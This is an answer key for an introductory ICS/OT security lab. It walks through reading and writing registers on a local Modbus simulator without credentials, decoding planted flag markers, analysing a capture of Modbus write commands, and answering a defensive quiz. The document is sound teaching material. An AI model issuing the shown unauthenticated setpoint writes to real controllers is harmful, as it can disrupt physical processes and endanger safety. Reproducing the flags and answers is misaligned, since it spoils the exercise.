# Answers: Industrial Control Systems and OT

Course: SEC-100 (Cybersecurity Essentials) · Module 32 · Level 100

Worked solutions for every lab exercise, with the reasoning and the dead ends worth knowing. All
output below was produced against the simulator in `../lab/`. The two markers are:

- **Read marker (Ex2):** `SEC100{m0dbus_trusts_everyone}`
- **Unauthenticated-write proof marker (Ex3):** `SEC100{unauth_write_moved_the_plc}`
- **Pcap write (Ex4):** function code **6** (Write Single Register) set register **40** to **1337**;
  a second write uses function code **5** (Write Single Coil) to set coil **0** ON.

Bring the lab up first:

```bash
cd ../lab
docker compose up -d --build
docker compose logs modbus-sim      # confirm the "listening / NO AUTH" banner
```

The commands below use the host client (`pip install -r requirements.txt` first). The container form
(`docker compose exec modbus-sim python /app/client.py ...`) gives identical results.

---

## Exercise 1 — Connect with no credentials and read the controller

```console
$ python3 client.py read-holding 0 10
[3073, 515, 0, 0, 0, 0, 0, 0, 0, 0]
$ python3 client.py read-input 0 10
[20, 42, 55, 0, 0, 0, 0, 0, 0, 0]
```

Reasoning:

- Holding register 0 = **3073** (`0x0C01`, the simulator's "device id"), register 1 = **515**
  (`0x0203`, "firmware v2.3"), and register 40 would read **10** (the pump setpoint's safe starting
  value — read it with `python3 client.py read-holding 40 1`).
- Input register 0 = **20** is the tank level (%), register 1 = **42** is line pressure (4.2 bar),
  register 2 = **55** is motor temperature (°C). Input registers are **read-only sensors** (FC 04).
- **The point:** the client sent a TCP connection and a Modbus request and got data back. It was never
  asked for a username, password, key, or token. On classic Modbus there is **no authentication** —
  reaching the port is all it takes.

`findings.txt` line, e.g.: `Ex1: read HR0=3073, HR40=10, IR0=20 with NO credentials — Modbus asked for
no authentication at all.`

Dead end worth knowing: if `read-holding` times out, the lab is not up or you used the wrong port.
Check `docker compose ps` and that you are talking to `127.0.0.1:5020`.

## Exercise 2 — Recover the planted marker

```console
$ python3 client.py read-holding 100 15
[21317, 17201, 12336, 31597, 12388, 25205, 29535, 29810, 30067, 29811, 24421, 30309, 29305, 28526, 25981]
$ python3 client.py decode-marker 100 24
SEC100{m0dbus_trusts_everyone}
```

Reasoning: each 16-bit register holds **two ASCII bytes, big-endian**. Take register 0 = `21317` =
`0x5345` → bytes `0x53 0x45` → `"SE"`; register 1 = `17201` = `0x4331` → `"C1"`; and so on. `decode-marker`
just does this unpacking for you (high byte then low byte), stopping at the first null. The marker is
`SEC100{m0dbus_trusts_everyone}`.

If you want to prove you understand the packing rather than trusting the helper:

```console
$ python3 - <<'PY'
regs=[21317,17201,12336,31597,12388,25205,29535,29810,30067,29811,24421,30309,29305,28526,25981]
print(bytes(b for r in regs for b in (r>>8, r&0xFF)).decode())
PY
SEC100{m0dbus_trusts_everyone}
```

Put `SEC100{m0dbus_trusts_everyone}` in `findings.txt`.

## Exercise 3 — Write a register and watch the plant react

Before state:

```console
$ python3 client.py read-input 0 10
[20, 42, 55, 0, 0, 0, 0, 0, 0, 0]
```

Tank level (IR0) = 20, alarm (IR9) = 0. Now perform the **unauthenticated write** of an overspeed
setpoint to holding register 40 and re-read:

```console
$ python3 client.py write-register 40 90
wrote 90 to holding register 40 (no auth required)
$ python3 client.py read-input 0 10
[100, 42, 55, 0, 0, 0, 0, 0, 0, 1]
```

The tank level (IR0) jumped to **100** and the alarm flag (IR9) latched to **1**. The container log
shows the simulated effect:

```console
$ docker compose logs modbus-sim | tail -1
... [PLC] ALARM: pump speed setpoint 90% exceeds safe limit 80% -- SIMULATED tank overflow.
```

The PLC's safety logic reacts to the unsafe setpoint by revealing a second marker at holding register
200:

```console
$ python3 client.py decode-marker 200 24
SEC100{unauth_write_moved_the_plc}
```

Reasoning: **FC 06 (Write Single Register)** carries only an address and a value — no credential — and
the device applied it. A setpoint write is a legitimate control action; the danger is that *anyone* who
can reach the port can issue it, and it has **physical meaning**. This is MITRE ATT&CK for ICS
*Unauthorized Command Message* (T0855) / *Modify Parameter* (T0836), and the overflow stands in for
*Loss of Safety* (T0880).

Reset the simulated plant before moving on:

```console
$ python3 client.py write-register 40 10     # safe setpoint
# or: docker compose restart modbus-sim
```

Put `SEC100{unauth_write_moved_the_plc}` in `findings.txt`.

## Exercise 4 — Analyse the captured attack traffic

```console
$ python3 -I pcap_read.py modbus_capture.pcap
#1  C->S  192.168.95.10->192.168.95.50  tid=1  FC03 Read Holding Registers   addr=0 qty=10
#2  S->C  192.168.95.50->192.168.95.10  tid=1  FC03 Read Holding Registers   10 regs: [3073, 515, 0, 0, 0, 0, 0, 0, 0, 0]
#3  C->S  192.168.95.10->192.168.95.50  tid=2  FC03 Read Holding Registers   addr=100 qty=16
#4  S->C  192.168.95.50->192.168.95.10  tid=2  FC03 Read Holding Registers   16 regs: [21317, 17201, ...]
#5  C->S  192.168.95.10->192.168.95.50  tid=3  FC06 Write Single Register    WRITE register 40 = 1337
#6  S->C  192.168.95.50->192.168.95.10  tid=3  FC06 Write Single Register    ack 40 = 1337
#7  C->S  192.168.95.10->192.168.95.50  tid=4  FC05 Write Single Coil        WRITE coil 0 = ON
#8  S->C  192.168.95.50->192.168.95.10  tid=4  FC05 Write Single Coil        ack 0 = 65280

8 Modbus PDU(s) decoded.
```

The equivalent with Wireshark/tshark, if you have it:

```console
$ tshark -r modbus_capture.pcap -Y modbus -T fields -e modbus.func_code -e modbus.reference_num -e modbus.regval_uint16
3    0
3    100
6    40    1337
6    40    1337
5    0
5    0
```

Reasoning / what to record:

- **Reads vs writes:** PDUs #1–#4 are **reads** (FC 03). PDUs #5/#7 are **writes**.
- **The write command the exercise asks for:** **Write Single Register (function code 6)** set
  **register 40 to 1337**. (On the real controller, register 40 is the pump-speed setpoint — the same
  register you drove in Exercise 3.)
- **The second write:** **Write Single Coil (function code 5)** set **coil 0 to ON**.
- **No authentication anywhere:** every PDU is request/response with addresses and values in clear
  text, after the 7-byte MBAP header (transaction id, protocol id = 0, length, unit id). There is no
  login, no key, nothing a defender could use to tell an authorised engineer from an intruder — which
  is exactly why **who** is allowed to talk to the device has to be enforced by the network.

`findings.txt` lines, e.g.:
`Ex4: FC6 Write Single Register set register 40 = 1337; FC5 Write Single Coil set coil 0 = ON; no auth in the capture.`

## Exercise 5 — Tie it together (grade yourself)

```console
$ python3 -I check.py
[PASS] Ex2  read-marker flag
[PASS] Ex3  unauthenticated-write proof flag
[PASS] Ex4  pcap: register written
[PASS] Ex4  pcap: write function code
[PASS] Ex4  pcap: coil write

5/5 checks passed.
```

The two reflective lines the exercise asks for:

- **(a) Which priority was violated first?** **Safety / availability.** The unauthenticated write
  pushed the process into an unsafe state (simulated overflow, latched alarm) — in OT, that is the
  worst outcome, ahead of any concern about confidentiality. The data in the registers was never
  secret; the ability to *command the process* was the real asset.
- **(b) One IEC 62443-style control that would have stopped the write:** **network segmentation into
  zones and conduits with an Industrial DMZ**, so that only a specific, authorised engineering host —
  reached through a logged jump host — can send write function codes to that controller, and an
  **OT-aware passive monitor** would alarm on a Write Single Register from any other source. Either one
  breaks the "anyone who can reach the port owns the plant" condition that the whole lab depends on.

Teardown:

```console
$ docker compose down
$ rm -f findings.txt
```

---

## Self-check quiz

1. **What does the "priority inversion" between IT and OT security refer to?**
   In OT, **safety and availability come first and confidentiality usually last**, the reverse of the
   IT instinct that puts confidentiality first. Keeping the process running safely outranks protecting
   the (often non-secret) data.

2. **Name the components a PLC, an HMI, and a historian, and say what each does.**
   A **PLC** is the controller that reads sensors and drives actuators by a control program; an **HMI**
   is the operator's screen for watching and controlling the process; a **historian** is the
   time-series database that records every process value over time.

3. **What is the difference between SCADA and a DCS?**
   **SCADA** supervises **many geographically distributed sites** (wide, supervisory); a **DCS**
   controls a **single large plant** with tightly coupled control (deep). Both coordinate PLCs/RTUs.

4. **Why is classic Modbus considered insecure, and what did the lab demonstrate about it?**
   It has **no authentication, encryption, or integrity checking** — anyone who can reach the port can
   read and write registers and coils. The lab read sensor/config registers and **wrote a setpoint with
   no credentials**, changing the simulated process.

5. **In the Purdue model, why is the Industrial DMZ (between Levels 3 and 4) important?**
   It is the controlled boundary that keeps **IT and OT from talking directly**. All traffic between
   the enterprise and control networks passes through brokers/jump hosts there, so there is no direct
   path from the internet to a controller.

6. **What is IT/OT convergence and why does it raise risk?**
   The trend of connecting OT to IT and cloud services (remote support, analytics, live data). Each new
   connection is a new path an attacker can follow from a compromised office network down toward
   controllers — the common **IT-first** intrusion pattern.

7. **Which modern ICS protocol was designed with security features, and what is the catch?**
   **OPC UA** supports authentication, signing, and encryption — but only **if it is configured** to use
   them; deployed with security disabled it is no safer than the legacy protocols.

8. **At awareness level, what made TRITON/TRISIS especially dangerous?**
   It targeted a **safety instrumented system (SIS)** — the controller whose job is to bring the process
   to a safe state in an emergency. Compromising it threatens **human safety** directly.

9. **Why can you not simply run an aggressive vulnerability scan against production OT?**
   Many ICS devices are fragile and were never built to tolerate unexpected traffic; scanning has
   **crashed real controllers**, so in OT a scan can cause an outage. Prefer **passive** monitoring and
   vendor-approved tools.

10. **Give two OT-specific mitigations, each tied to a framework idea.**
    Any two: **zones and conduits / least-privilege conduit rules** (IEC 62443); an **Industrial DMZ and
    brokered remote access via a jump host** (Purdue/NIST SP 800-82); **passive OT-aware monitoring**
    that alarms on unauthorized command messages (MITRE ATT&CK for ICS); **data diodes** for one-way
    historian export; **isolating the SIS**; **patching only in maintenance windows with compensating
    controls**.
